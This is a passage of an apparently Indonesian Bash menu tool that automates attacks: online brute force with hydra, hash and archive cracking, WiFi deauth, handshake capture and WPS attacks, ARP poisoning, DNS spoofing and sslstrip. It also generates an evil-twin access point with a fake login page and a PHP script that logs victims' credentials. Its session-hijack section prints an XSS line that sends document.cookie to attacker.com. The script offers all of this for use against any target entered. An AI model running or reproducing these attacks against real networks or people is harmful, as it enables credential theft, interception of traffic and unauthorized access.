        hashcat -m "$hash_type" -a 0 "$hash_file" "$wordlist" --force 2>/dev/null
        echo ""
        hashcat -m "$hash_type" --show "$hash_file" 2>/dev/null
    else
        warning "hashcat tidak terinstall."
        echo -e "${YELLOW}Install: apt install hashcat${NC}"
    fi
    pause
}

run_pass_hydra() {
    banner
    header "HYDRA — Online Brute Force Attack"
    echo ""
    install_if_missing "hydra"
    echo -ne "${GREEN}[→]${NC} Target IP: "
    read -r target
    [[ -z "$target" ]] && { warning "Batal"; pause; return; }
    echo ""
    echo -e "${YELLOW}Pilih service:${NC}"
    echo "  1) SSH (port 22)"
    echo "  2) FTP (port 21)"
    echo "  3) HTTP POST form"
    echo "  4) MySQL (port 3306)"
    echo "  5) RDP (port 3389)"
    echo "  6) Custom service"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r hydra_service
    echo -ne "${GREEN}[→]${NC} Username (atau file): "
    read -r hydra_user
    [[ -z "$hydra_user" ]] && { warning "Batal"; pause; return; }
    echo -ne "${GREEN}[→]${NC} Password (atau file): "
    read -r hydra_pass
    [[ -z "$hydra_pass" ]] && hydra_pass="/usr/share/wordlists/dirb/common.txt"
    case $hydra_service in
        1) hydra -l "$hydra_user" -P "$hydra_pass" ssh://"$target" 2>/dev/null ;;
        2) hydra -l "$hydra_user" -P "$hydra_pass" ftp://"$target" 2>/dev/null ;;
        3)
            echo -ne "${GREEN}[→]${NC} Login page URL: "
            read -r form_url
            echo -ne "${GREEN}[→]${NC} POST data (contoh: user=^USER^&pass=^PASS^): "
            read -r post_data
            echo -ne "${GREEN}[→]${NC} Error message on fail: "
            read -r fail_msg
            hydra -l "$hydra_user" -P "$hydra_pass" "$target" http-post-form "/:$post_data:$fail_msg" 2>/dev/null
            ;;
        4) hydra -l "$hydra_user" -P "$hydra_pass" mysql://"$target" 2>/dev/null ;;
        5) hydra -l "$hydra_user" -P "$hydra_pass" rdp://"$target" 2>/dev/null ;;
        6)
            echo -ne "${GREEN}[→]${NC} Port: "
            read -r custom_port
            echo -ne "${GREEN}[→]${NC} Service protocol: "
            read -r custom_svc
            hydra -l "$hydra_user" -P "$hydra_pass" -s "$custom_port" "$target" "$custom_svc" 2>/dev/null
            ;;
    esac
    pause
}

run_pass_crunch() {
    banner
    header "CRUNCH — Wordlist Generator"
    echo ""
    install_if_missing "crunch"
    echo -ne "${GREEN}[→]${NC} Min length: "
    read -r min_len
    echo -ne "${GREEN}[→]${NC} Max length: "
    read -r max_len
    [[ -z "$min_len" || -z "$max_len" ]] && { warning "Batal"; pause; return; }
    echo -ne "${GREEN}[→]${NC} Character set (contoh: abcdef123 atau default): "
    read -r charset
    [[ -z "$charset" ]] && charset="abcdefghijklmnopqrstuvwxyz0123456789"
    echo -ne "${GREEN}[→]${NC} Output file (default: stdout): "
    read -r out_file
    echo ""
    if [[ -n "$out_file" ]]; then
        info "Generating wordlist to $out_file..."
        crunch "$min_len" "$max_len" "$charset" -o "$out_file" 2>/dev/null
    else
        crunch "$min_len" "$max_len" "$charset" 2>/dev/null | head -100
        echo -e "${DIM}... (menampilkan 100 first)${NC}"
    fi
    pause
}

run_pass_cewl() {
    banner
    header "CEWL — Custom Wordlist from Website"
    echo ""
    install_if_missing "cewl"
    echo -ne "${GREEN}[→]${NC} Target URL: "
    read -r url
    [[ -z "$url" ]] && { warning "Batal"; pause; return; }
    echo -ne "${GREEN}[→]${NC} Min word length (default: 3): "
    read -r min_word
    [[ -z "$min_word" ]] && min_word="3"
    echo -ne "${GREEN}[→]${NC} Output file (default: stdout): "
    read -r out_file
    echo ""
    if command -v cewl &>/dev/null; then
        if [[ -n "$out_file" ]]; then
            cewl -m "$min_word" -w "$out_file" "$url" 2>/dev/null
            success "Wordlist saved: $out_file"
        else
            cewl -m "$min_word" "$url" 2>/dev/null | head -50
        fi
    else
        warning "cewl tidak terinstall."
        echo -e "${YELLOW}Install: apt install cewl${NC}"
        echo ""
        info "Fallback: scraping words from page..."
        curl -s "$url" 2>/dev/null | tr ' ' '\n' | tr -d '[:punct:]' | sort -u | head -50
    fi
    pause
}

run_pass_rainbow() {
    banner
    header "RAINBOW CRACK — Rainbow Table Attack"
    echo ""
    install_if_missing "rcracki_mt"
    echo -ne "${GREEN}[→]${NC} Hash to crack: "
    read -r hash
    [[ -z "$hash" ]] && { warning "Batal"; pause; return; }
    echo -ne "${GREEN}[→]${NC} Rainbow table path (default: /usr/share/rainbowcrack): "
    read -r rt_path
    [[ -z "$rt_path" ]] && rt_path="/usr/share/rainbowcrack"
    echo ""
    if command -v rcracki_mt &>/dev/null; then
        rcracki_mt "$rt_path" -h "$hash" 2>/dev/null
    else
        warning "rcracki_mt tidak terinstall."
        echo -e "${YELLOW}Install: apt install rainbowcrack${NC}"
        echo ""
        echo -e "${YELLOW}Online rainbow table: https://crackstation.net${NC}"
        echo -e "${YELLOW}Or use: https://hashes.com${NC}"
    fi
    pause
}

run_pass_wordlist() {
    banner
    header "WORDLIST TOOLS — Wordlist Management"
    echo ""
    echo "  1) Show wordlist stats"
    echo "  2) Merge wordlists"
    echo "  3) Sort & unique wordlists"
    echo "  4) Generate from pattern"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r wl_choice
    case $wl_choice in
        1)
            echo -ne "${GREEN}[→]${NC} Path to wordlist: "
            read -r wl_path
            [[ -f "$wl_path" ]] && {
                echo -e "${YELLOW}Size:${NC} $(ls -lh "$wl_path" | awk '{print $5}')"
                echo -e "${YELLOW}Lines:${NC} $(wc -l < "$wl_path")"
                echo -e "${YELLOW}Unique:${NC} $(sort -u "$wl_path" | wc -l)"
                echo -e "${YELLOW}Top 10:${NC}"
                sort "$wl_path" | uniq -c | sort -rn | head -10
            } || warning "File not found"
            ;;
        2)
            echo -ne "${GREEN}[→]${NC} Wordlist 1: "
            read -r wl1
            echo -ne "${GREEN}[→]${NC} Wordlist 2: "
            read -r wl2
            echo -ne "${GREEN}[→]${NC} Output: "
            read -r wl_out
            [[ -f "$wl1" && -f "$wl2" && -n "$wl_out" ]] && {
                cat "$wl1" "$wl2" | sort -u > "$wl_out"
                success "Merged: $wl_out ($(wc -l < "$wl_out") entries)"
            } || warning "File not found"
            ;;
        3)
            echo -ne "${GREEN}[→]${NC} Wordlist path: "
            read -r wl_sort
            echo -ne "${GREEN}[→]${NC} Output: "
            read -r wl_sorted
            [[ -f "$wl_sort" && -n "$wl_sorted" ]] && {
                sort -u "$wl_sort" > "$wl_sorted"
                success "Sorted & unique: $wl_sorted ($(wc -l < "$wl_sorted") entries)"
            } || warning "File not found"
            ;;
        4)
            echo -ne "${GREEN}[→]${NC} Pattern (contoh: Fsociety@20##): "
            read -r pattern
            echo -ne "${GREEN}[→]${NC} Output: "
            read -r pattern_out
            [[ -n "$pattern" && -n "$pattern_out" ]] && {
                crunch $(echo "$pattern" | wc -c) $(echo "$pattern" | wc -c) -t "$pattern" -o "$pattern_out" 2>/dev/null
                success "Generated: $pattern_out"
            } || warning "Pattern required"
            ;;
    esac
    pause
}

run_pass_zip() {
    banner
    header "ZIP/PDF CRACK — Crack Archive & Document Passwords"
    echo ""
    install_if_missing "john"
    echo -ne "${GREEN}[→]${NC} Path to protected file (.zip/.pdf): "
    read -r prot_file
    [[ -z "$prot_file" || ! -f "$prot_file" ]] && { warning "File gak ditemukan!"; pause; return; }
    echo -ne "${GREEN}[→]${NC} Wordlist (default: $BH_DIR/wordlists/passwords/common.txt): "
    read -r wordlist
    [[ -z "$wordlist" ]] && wordlist="$BH_DIR/wordlists/passwords/common.txt"
    [[ ! -f "$wordlist" ]] && wordlist="/tmp/fs_pass.txt" && echo -e "password\n123456\nadmin\nroot" > "$wordlist"
    echo ""
    local ext="${prot_file##*.}"
    case $ext in
        zip|ZIP)
            info "Extracting hash with zip2john..."
            zip2john "$prot_file" > /tmp/zip_hash.txt 2>/dev/null
            john --wordlist="$wordlist" /tmp/zip_hash.txt 2>/dev/null
            echo ""
            john --show /tmp/zip_hash.txt 2>/dev/null
            ;;
        pdf|PDF)
            info "Extracting hash with pdf2john..."
            pdf2john "$prot_file" > /tmp/pdf_hash.txt 2>/dev/null
            john --wordlist="$wordlist" /tmp/pdf_hash.txt 2>/dev/null
            echo ""
            john --show /tmp/pdf_hash.txt 2>/dev/null
            ;;
        rar|RAR)
            info "Extracting hash with rar2john..."
            rar2john "$prot_file" > /tmp/rar_hash.txt 2>/dev/null
            john --wordlist="$wordlist" /tmp/rar_hash.txt 2>/dev/null
            echo ""
            john --show /tmp/rar_hash.txt 2>/dev/null
            ;;
        *)
            warning "Format $ext belum didukung. Coba: zip, pdf, rar"
            ;;
    esac
    pause
}

# ══════════════════════════════════════════════════════════════
# CAT 7: WIRELESS — WiFi & Wireless Attacks
# ══════════════════════════════════════════════════════════════
show_hacker_cat7() {
    while true; do
        banner
        header " CAT 7 — WIRELESS (8 tools)"
        echo ""
        echo -e "${RED}  1)${NC} Aircrack-ng Suite — Full WiFi cracking suite"
        echo -e "${RED}  2)${NC} Handshake Capture — Capture WPA/WPA2 handshake"
        echo -e "${RED}  3)${NC} Evil Twin AP      — Rogue access point attack"
        echo -e "${RED}  4)${NC} Deauth Attack     — Deauthentication attack"
        echo -e "${RED}  5)${NC} WPS Attack        — WPS brute force / PIN attack"
        echo -e "${RED}  6)${NC} WiFi Scanner      — Scan & enumerate WiFi networks"
        echo -e "${RED}  7)${NC} Bluetooth Attack  — Bluetooth device scanning"
        echo -e "${RED}  8)${NC} SDR Basics        — Software-defined radio tools"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1) run_wifi_aircrack ;;
            2) run_wifi_handshake ;;
            3) run_wifi_evil_twin ;;
            4) run_wifi_deauth ;;
            5) run_wifi_wps ;;
            6) run_wifi_scan ;;
            7) run_wifi_bluetooth ;;
            8) run_wifi_sdr ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

run_wifi_aircrack() {
    banner
    header "AIRCRACK-NG SUITE — Full WiFi Cracking Suite"
    echo ""
    install_if_missing "aircrack-ng"
    echo -ne "${GREEN}[→]${NC} Wireless interface (contoh: wlan0): "
    read -r iface
    [[ -z "$iface" ]] && { warning "Batal"; pause; return; }
    echo ""
    echo -e "${YELLOW}Pilih tool:${NC}"
    echo "  1) airmon-ng start — Enable monitor mode"
    echo "  2) airmon-ng stop  — Disable monitor mode"
    echo "  3) airodump-ng     — Capture packets"
    echo "  4) aircrack-ng     — Crack WEP/WPA"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r air_choice
    case $air_choice in
        1)
            airmon-ng start "$iface" 2>/dev/null
            success "Monitor mode enabled on ${iface}mon"
            ;;
        2)
            airmon-ng stop "${iface}mon" 2>/dev/null
            airmon-ng stop "$iface" 2>/dev/null
            sudo systemctl restart NetworkManager 2>/dev/null
            success "Monitor mode disabled"
            ;;
        3)
            echo -ne "${GREEN}[→]${NC} BSSID target (optional): "
            read -r bssid
            echo -ne "${GREEN}[→]${NC} Channel (optional): "
            read -r channel
            local cmd="airodump-ng ${iface}mon"
            [[ -n "$bssid" ]] && cmd="$cmd --bssid $bssid"
            [[ -n "$channel" ]] && cmd="$cmd -c $channel"
            cmd="$cmd -w /tmp/aircapture"
            info "Starting capture... Ctrl+C to stop"
            eval "$cmd" 2>/dev/null
            ;;
        4)
            echo -ne "${GREEN}[→]${NC} Path to capture file (.cap): "
            read -r cap_file
            [[ -f "$cap_file" ]] && aircrack-ng "$cap_file" 2>/dev/null || warning "File not found"
            ;;
    esac
    pause
}

run_wifi_handshake() {
    banner
    header "HANDSHAKE CAPTURE — Capture WPA/WPA2 Handshake"
    echo ""
    install_if_missing "aircrack-ng"
    echo -ne "${GREEN}[→]${NC} Interface (monitor mode): "
    read -r iface
    [[ -z "$iface" ]] && { warning "Batal"; pause; return; }
    echo -ne "${GREEN}[→]${NC} Target BSSID (contoh: AA:BB:CC:DD:EE:FF): "
    read -r bssid
    echo -ne "${GREEN}[→]${NC} Target channel: "
    read -r channel
    echo -ne "${GREEN}[→]${NC} Output file (default: /tmp/handshake): "
    read -r out_file
    [[ -z "$out_file" ]] && out_file="/tmp/handshake"
    echo ""
    info "Mengarahkan airodump ke target..."
    echo -e "${YELLOW}1) Jalankan di terminal 1: airodump-ng $iface --bssid $bssid -c $channel -w $out_file${NC}"
    echo -e "${YELLOW}2) Di terminal 2, jalankan deauth: aireplay-ng -0 5 -a $bssid $iface${NC}"
    echo -e "${YELLOW}3) Tunggu sampai [WPA handshake] muncul di airodump${NC}"
    echo ""
    if confirm "Mulai capture sekarang?"; then
        airodump-ng "$iface" --bssid "$bssid" -c "$channel" -w "$out_file" 2>/dev/null &
        local pid=$!
        sleep 3
        aireplay-ng -0 3 -a "$bssid" "$iface" 2>/dev/null
        sleep 5
        kill $pid 2>/dev/null
        if [[ -f "${out_file}-01.cap" ]]; then
            success "Handshake captured: ${out_file}-01.cap"
            echo -e "${YELLOW}Crack dengan: aircrack-ng -w wordlist.txt ${out_file}-01.cap${NC}"
        else
            warning "Belum dapat handshake. Coba lagi dengan deauth lebih agresif."
        fi
    fi
    pause
}

run_wifi_evil_twin() {
    banner
    header "EVIL TWIN AP — Rogue Access Point Attack"
    echo ""
    echo -e "${RED}[!] Butuh interface wireless & root${NC}"
    echo ""
    install_if_missing "hostapd"
    install_if_missing "dnsmasq"
    echo -ne "${GREEN}[→]${NC} Nama SSID (fake AP): "
    read -r ssid
    [[ -z "$ssid" ]] && ssid="Free WiFi"
    echo -ne "${GREEN}[→]${NC} Interface wireless: "
    read -r iface
    [[ -z "$iface" ]] && iface="wlan0"
    echo -ne "${GREEN}[→]${NC} Channel: "
    read -r channel
    [[ -z "$channel" ]] && channel="6"
    local ap_dir="$BH_DIR/output/evil_twin_$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$ap_dir"
    cat > "$ap_dir/hostapd.conf" << HOSTAPDEOF
interface=$iface
driver=nl80211
ssid=$ssid
hw_mode=g
channel=$channel
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
HOSTAPDEOF
    cat > "$ap_dir/dnsmasq.conf" << DNSMASQEOF
interface=$iface
dhcp-range=192.168.1.2,192.168.1.100,255.255.255.0,24h
dhcp-option=3,192.168.1.1
dhcp-option=6,192.168.1.1
server=8.8.8.8
log-queries
log-dhcp
address=/#/192.168.1.1
DNSMASQEOF
    cat > "$ap_dir/index.html" << HTMLEOF
<!DOCTYPE html>
<html><head><title>WiFi Login</title>
<style>body{font-family:Arial;background:linear-gradient(135deg,#667eea,#764ba2);color:#fff;padding:20px}
.card{background:#fff;border-radius:20px;padding:30px;max-width:400px;margin:30px auto;color:#333}
input{width:100%;padding:12px;margin:8px 0;border:2px solid #eee;border-radius:12px;font-size:16px}
button{width:100%;padding:14px;background:#667eea;color:#fff;border:none;border-radius:12px;font-size:18px}
</style></head><body>
<h1>$ssid</h1>
<div class="card">
<form method="POST" action="captive.php">
<input type="text" name="username" placeholder="Username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Connect</button>
</form></div></body></html>
HTMLEOF
    cat > "$ap_dir/captive.php" << 'PHPEOF'
<?php
$logfile = "creds.txt";
$data = "";
foreach ($_POST as $k => $v) { $data .= "$k: $v\n"; }
$data .= "IP: " . $_SERVER['REMOTE_ADDR'] . " | " . date('Y-m-d H:i:s') . "\n---\n";
file_put_contents($logfile, $data, FILE_APPEND);
header("Location: http://www.google.com");
exit;
PHPEOF
    echo ""
    echo -e "${YELLOW}══════ EVIL TWIN AP CONFIG ══════${NC}"
    echo -e "  SSID:      ${GREEN}$ssid${NC}"
    echo -e "  Interface: ${GREEN}$iface${NC}"
    echo -e "  Channel:   ${GREEN}$channel${NC}"
    echo -e "  Gateway:   ${GREEN}192.168.1.1${NC}"
    echo ""
    echo -e "${YELLOW}Deploy (root):${NC}"
    echo "  airmon-ng check kill"
    echo "  ip link set $iface up"
    echo "  ip addr add 192.168.1.1/24 dev $iface"
    echo "  hostapd $ap_dir/hostapd.conf &"
    echo "  dnsmasq -C $ap_dir/dnsmasq.conf -d &"
    echo "  php -S 192.168.1.1:80 -t $ap_dir"
    echo ""
    info "Credentials log: tail -f $ap_dir/creds.txt"
    pause
}

run_wifi_deauth() {
    banner
    header "DEAUTH ATTACK — Deauthentication Attack"
    echo ""
    install_if_missing "aircrack-ng"
    echo -ne "${GREEN}[→]${NC} Interface (monitor mode): "
    read -r iface
    [[ -z "$iface" ]] && { warning "Batal"; pause; return; }
    echo -ne "${GREEN}[→]${NC} Target BSSID (AP MAC): "
    read -r bssid
    echo -ne "${GREEN}[→]${NC} Client MAC (opsional, kosong = broadcast): "
    read -r client
    echo -ne "${GREEN}[→]${NC} Jumlah deauth packets (default: 10): "
    read -r count
    [[ -z "$count" ]] && count="10"
    echo ""
    info "Menjalankan deauth attack..."
    if [[ -n "$client" ]]; then
        aireplay-ng -0 "$count" -a "$bssid" -c "$client" "$iface" 2>/dev/null
    else
        aireplay-ng -0 "$count" -a "$bssid" "$iface" 2>/dev/null
    fi
    pause
}

run_wifi_wps() {
    banner
    header "WPS ATTACK — WPS Brute Force / PIN Attack"
    echo ""
    install_if_missing "reaver"
    install_if_missing "bully"
    echo -ne "${GREEN}[→]${NC} Interface (monitor mode): "
    read -r iface
    [[ -z "$iface" ]] && { warning "Batal"; pause; return; }
    echo -ne "${GREEN}[→]${NC} Target BSSID: "
    read -r bssid
    [[ -z "$bssid" ]] && { warning "Batal"; pause; return; }
    echo ""
    echo -e "${YELLOW}Pilih tool:${NC}"
    echo "  1) Reaver — WPS PIN attack"
    echo "  2) Bully  — WPS brute force"
    echo "  3) Wash   — Scan WPS-enabled APs"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r wps_choice
    case $wps_choice in
        1)
            echo -ne "${GREEN}[→]${NC} Channel: "
            read -r ch
            reaver -i "$iface" -b "$bssid" -c "$ch" -vv 2>/dev/null
            ;;
        2)
            bully "$iface" -b "$bssid" 2>/dev/null
            ;;
        3)
            wash -i "$iface" 2>/dev/null
            ;;
    esac
    pause
}

run_wifi_scan() {
    banner
    header "WIFI SCANNER — Scan & Enumerate WiFi Networks"
    echo ""
    install_if_missing "aircrack-ng"
    echo -ne "${GREEN}[→]${NC} Interface: "
    read -r iface
    [[ -z "$iface" ]] && iface="wlan0"
    echo ""
    echo -e "${YELLOW}Pilih mode:${NC}"
    echo "  1) Managed mode scan"
    echo "  2) Monitor mode scan (airodump)"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r scan_mode
    case $scan_mode in
        1)
            if command -v nmcli &>/dev/null; then
                nmcli dev wifi list 2>/dev/null
            else
                iwlist "$iface" scan 2>/dev/null | grep -E "ESSID|Channel|Signal|Encryption" | head -40
            fi
            ;;
        2)
            airmon-ng start "$iface" &>/dev/null
            timeout 10 airodump-ng "${iface}mon" 2>/dev/null
            airmon-ng stop "${iface}mon" &>/dev/null
            ;;
    esac
    pause
}

run_wifi_bluetooth() {
    banner
    header "BLUETOOTH ATTACK — Bluetooth Device Scanning"
    echo ""
    install_if_missing "bluez"
    echo -ne "${GREEN}[→]${NC} Bluetooth adapter (default: hci0): "
    read -r bt_dev
    [[ -z "$bt_dev" ]] && bt_dev="hci0"
    echo ""
    echo -e "${YELLOW}Pilih tool:${NC}"
    echo "  1) Scan devices (hcitool scan)"
    echo "  2) Scan services (sdptool browse)"
    echo "  3) Bluetooth info"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r bt_choice
    case $bt_choice in
        1)
            info "Scanning Bluetooth devices..."
            hcitool -i "$bt_dev" scan 2>/dev/null || hcitool scan 2>/dev/null
            ;;
        2)
            echo -ne "${GREEN}[→]${NC} Target MAC: "
            read -r bt_mac
            [[ -n "$bt_mac" ]] && sdptool browse "$bt_mac" 2>/dev/null || warning "No target"
            ;;
        3)
            hciconfig -a 2>/dev/null
            echo ""
            hcitool dev 2>/dev/null
            ;;
    esac
    pause
}

run_wifi_sdr() {
    banner
    header "SDR BASICS — Software-Defined Radio Tools"
    echo ""
    install_if_missing "gnuradio"
    install_if_missing "gqrx-sdr"
    echo -e "${YELLOW}SDR tools:${NC}"
    echo "  1) rtl_test   — Test RTL-SDR dongle"
    echo "  2) rtl_sdr    — Capture raw IQ data"
    echo "  3) gqrx       — SDR GUI receiver"
    echo "  4) GNU Radio  — Flowgraph designer"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r sdr_choice
    case $sdr_choice in
        1) rtl_test 2>/dev/null ;;
        2)
            echo -ne "${GREEN}[→]${NC} Frequency (Hz, contoh: 100000000): "
            read -r freq
            echo -ne "${GREEN}[→]${NC} Sample rate (default: 2400000): "
            read -r rate
            [[ -z "$rate" ]] && rate="2400000"
            echo -ne "${GREEN}[→]${NC} Output file: "
            read -r out_file
            [[ -z "$out_file" ]] && out_file="/tmp/sdr_capture.bin"
            rtl_sdr -f "$freq" -s "$rate" "$out_file" 2>/dev/null
            success "Captured: $out_file"
            ;;
        3) gqrx &>/dev/null & ;;
        4) gnuradio-companion &>/dev/null & ;;
    esac
    pause
}

# ══════════════════════════════════════════════════════════════
# CAT 8: SNIFFING — Sniffing & MITM Attacks
# ══════════════════════════════════════════════════════════════
show_hacker_cat8() {
    while true; do
        banner
        header " CAT 8 — SNIFFING (8 tools)"
        echo ""
        echo -e "${RED}  1)${NC} Wireshark         — Network protocol analyzer"
        echo -e "${RED}  2)${NC} Tcpdump            — CLI packet capture"
        echo -e "${RED}  3)${NC} Ettercap           — MITM attack framework"
        echo -e "${RED}  4)${NC} MITMf              — Man-in-the-Middle framework"
        echo -e "${RED}  5)${NC} DNS Spoof          — DNS spoofing attack"
        echo -e "${RED}  6)${NC} SSLstrip           — HTTPS downgrade attack"
        echo -e "${RED}  7)${NC} Session Hijack     — Cookie/session hijacking"
        echo -e "${RED}  8)${NC} ARP Spoof          — ARP cache poisoning"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1) run_sniff_wireshark ;;
            2) run_sniff_tcpdump ;;
            3) run_sniff_ettercap ;;
            4) run_sniff_mitmf ;;
            5) run_sniff_dns_spoof ;;
            6) run_sniff_sslstrip ;;
            7) run_sniff_session ;;
            8) run_sniff_arp ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

run_sniff_wireshark() {
    banner
    header "WIRESHARK — Network Protocol Analyzer"
    echo ""
    install_if_missing "wireshark"
    echo -ne "${GREEN}[→]${NC} Interface (contoh: eth0): "
    read -r iface
    if command -v wireshark &>/dev/null; then
        if [[ -n "$iface" ]]; then
            wireshark -k -i "$iface" &
        else
            wireshark &
        fi
        success "Wireshark diluncurkan!"
    else
        if command -v tshark &>/dev/null; then
            info "Wireshark GUI tidak ada, menggunakan tshark..."
            echo -ne "${GREEN}[→]${NC} Filter (contoh: port 80): "
            read -r filter
            [[ -z "$filter" ]] && filter=""
            tshark -i "$iface" -f "$filter" 2>/dev/null
        else
            warning "Wireshark/tshark tidak terinstall."
            echo -e "${YELLOW}Install: apt install wireshark${NC}"
        fi
    fi
    pause
}

run_sniff_tcpdump() {
    banner
    header "TCPDUMP — CLI Packet Capture"
    echo ""
    install_if_missing "tcpdump"
    echo -ne "${GREEN}[→]${NC} Interface (default: eth0): "
    read -r iface
    [[ -z "$iface" ]] && iface="eth0"
    echo -ne "${GREEN}[→]${NC} Filter (contoh: port 80 or host 1.2.3.4): "
    read -r filter
    echo -ne "${GREEN}[→]${NC} Jumlah packets (default: 50): "
    read -r count
    [[ -z "$count" ]] && count="50"
    echo -ne "${GREEN}[→]${NC} Output file (opsional): "
    read -r out_file
    echo ""
    if [[ -n "$out_file" ]]; then
        tcpdump -i "$iface" -c "$count" -w "$out_file" $filter 2>/dev/null
        success "Captured: $out_file"
    else
        tcpdump -i "$iface" -c "$count" -XX $filter 2>/dev/null
    fi
    pause
}

run_sniff_ettercap() {
    banner
    header "ETTERCAP — MITM Attack Framework"
    echo ""
    install_if_missing "ettercap-graphical"
    echo -ne "${GREEN}[→]${NC} Target 1 (IP): "
    read -r target1
    echo -ne "${GREEN}[→]${NC} Target 2 (IP, or ALL for all hosts): "
    read -r target2
    echo ""
    echo -e "${YELLOW}Pilih mode:${NC}"
    echo "  1) GUI mode (ettercap -G)"
    echo "  2) CLI sniff (text only)"
    echo "  3) MITM attack (ARP poisoning)"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r et_choice
    case $et_choice in
        1) ettercap -G &>/dev/null & ;;
        2)
            if [[ -n "$target1" && "$target2" != "ALL" ]]; then
                ettercap -T -i "$(ip route | grep default | awk '{print $5}' | head -1)" -M arp /"$target1"// /"$target2"// 2>/dev/null
            else
                ettercap -T -i "$(ip route | grep default | awk '{print $5}' | head -1)" 2>/dev/null
            fi
            ;;
        3)
            echo -e "${YELLOW}Target 1 biasanya gateway, Target 2 = korban${NC}"
            ettercap -T -q -i "$(ip route | grep default | awk '{print $5}' | head -1)" -M arp /"$target1"// /"$target2"// 2>/dev/null
            ;;
    esac
    pause
}

run_sniff_mitmf() {
    banner
    header "MITMF — Man-in-the-Middle Framework"
    echo ""
    install_if_missing "mitmf"
    if command -v mitmf &>/dev/null; then
        echo -ne "${GREEN}[→]${NC} Target IP: "
        read -r target
        echo -ne "${GREEN}[→]${NC} Gateway IP: "
        read -r gateway
        [[ -z "$target" || -z "$gateway" ]] && { warning "Target dan gateway diperlukan!"; pause; return; }
        echo ""
        echo -e "${YELLOW}Pilih attack:${NC}"
        echo "  1) ARP poisoning + sniff"
        echo "  2) SSLstrip"
        echo "  3) Session hijacking"
        echo ""
        echo -ne "${GREEN}[→]${NC} Pilih: "
        read -r mitmf_choice
        case $mitmf_choice in
            1) mitmf --arp --target "$target" --gateway "$gateway" 2>/dev/null ;;
            2) mitmf --arp --target "$target" --gateway "$gateway" --sslstrip 2>/dev/null ;;
            3) mitmf --arp --target "$target" --gateway "$gateway" --session 2>/dev/null ;;
        esac
    else
        warning "mitmf tidak terinstall."
        echo -e "${YELLOW}Install: apt install mitmf${NC}"
    fi
    pause
}

run_sniff_dns_spoof() {
    banner
    header "DNS SPOOF — DNS Spoofing Attack"
    echo ""
    install_if_missing "ettercap-graphical"
    echo -ne "${GREEN}[→]${NC} Target IP: "
    read -r target
    echo -ne "${GREEN}[→]${NC} Spoof domain (contoh: google.com): "
    read -r domain
    echo -ne "${GREEN}[→]${NC} Redirect to IP: "
    read -r redirect
    [[ -z "$target" || -z "$domain" || -z "$redirect" ]] && { warning "Semua field harus diisi!"; pause; return; }
    echo ""
    local dns_file="/tmp/etter.dns"
    echo "$domain A $redirect" > "$dns_file"
    echo "*.$domain A $redirect" >> "$dns_file"
    info "DNS spoof file: $dns_file"
    echo ""
    echo -e "${YELLOW}Jalankan:${NC}"
    echo "  ettercap -T -M arp /$target// /$(ip route | grep default | awk '{print $3}')// -P dns_spoof -d"
    echo ""
    info "File config DNS:"
    cat "$dns_file"
    pause
}

run_sniff_sslstrip() {
    banner
    header "SSLSTRIP — HTTPS Downgrade Attack"
    echo ""
    install_if_missing "sslstrip"
    if command -v sslstrip &>/dev/null; then
        echo -ne "${GREEN}[→]${NC} Listening port (default: 10000): "
        read -r listen_port
        [[ -z "$listen_port" ]] && listen_port="10000"
        echo ""
        info "Starting sslstrip on port $listen_port..."
        echo -e "${YELLOW}Konfigurasi iptables untuk redirect HTTP ke sslstrip:${NC}"
        echo "  iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port $listen_port"
        echo ""
        if confirm "Jalankan sslstrip?"; then
            sslstrip -l "$listen_port" 2>/dev/null &
            success "sslstrip running on port $listen_port"
            echo -e "${YELLOW}Matikan: kill $(pgrep -f sslstrip)${NC}"
        fi
    else
        warning "sslstrip tidak terinstall."
        echo -e "${YELLOW}Install: apt install sslstrip${NC}"
    fi
    pause
}

run_sniff_session() {
    banner
    header "SESSION HIJACK — Cookie/Session Hijacking"
    echo ""
    echo -ne "${GREEN}[→]${NC} Interface: "
    read -r iface
    [[ -z "$iface" ]] && iface="eth0"
    echo ""
    echo -e "${YELLOW}Mencari session cookies di traffic...${NC}"
    echo -e "${YELLOW}Gunakan filter:${NC}"
    echo ""
    echo "  tcpdump -i $iface -A -l | grep -Ei 'cookie|session|token|auth'"
    echo ""
    echo -e "${YELLOW}Atau dengan ettercap:${NC}"
    echo "  ettercap -T -i $iface | grep -Ei 'cookie|session|token|auth'"
    echo ""
    echo -e "${YELLOW}Cookie stealing dengan XSS:${NC}"
    echo '  <script>new Image().src="http://attacker.com/steal.php?c="+document.cookie</script>'
    echo ""
    info "Session hijack manual"
    if confirm "Start packet capture and filter for cookies?"; then
        timeout 15 tcpdump -i "$iface" -A -l 2>/dev/null | grep -Ei "cookie|session|token|auth" | head -20
    fi
    pause
}

run_sniff_arp() {
    banner
    header "ARP SPOOF — ARP Cache Poisoning"
    echo ""
    install_if_missing "arpspoof"
    install_if_missing "dsniff"
    echo -ne "${GREEN}[→]${NC} Interface: "
    read -r iface
    [[ -z "$iface" ]] && iface="eth0"
    echo -ne "${GREEN}[→]${NC} Target IP (victim): "
    read -r target
    echo -ne "${GREEN}[→]${NC} Gateway IP (router): "
    read -r gateway
    [[ -z "$target" || -z "$gateway" ]] && { warning "Target dan gateway diperlukan!"; pause; return; }
    echo ""
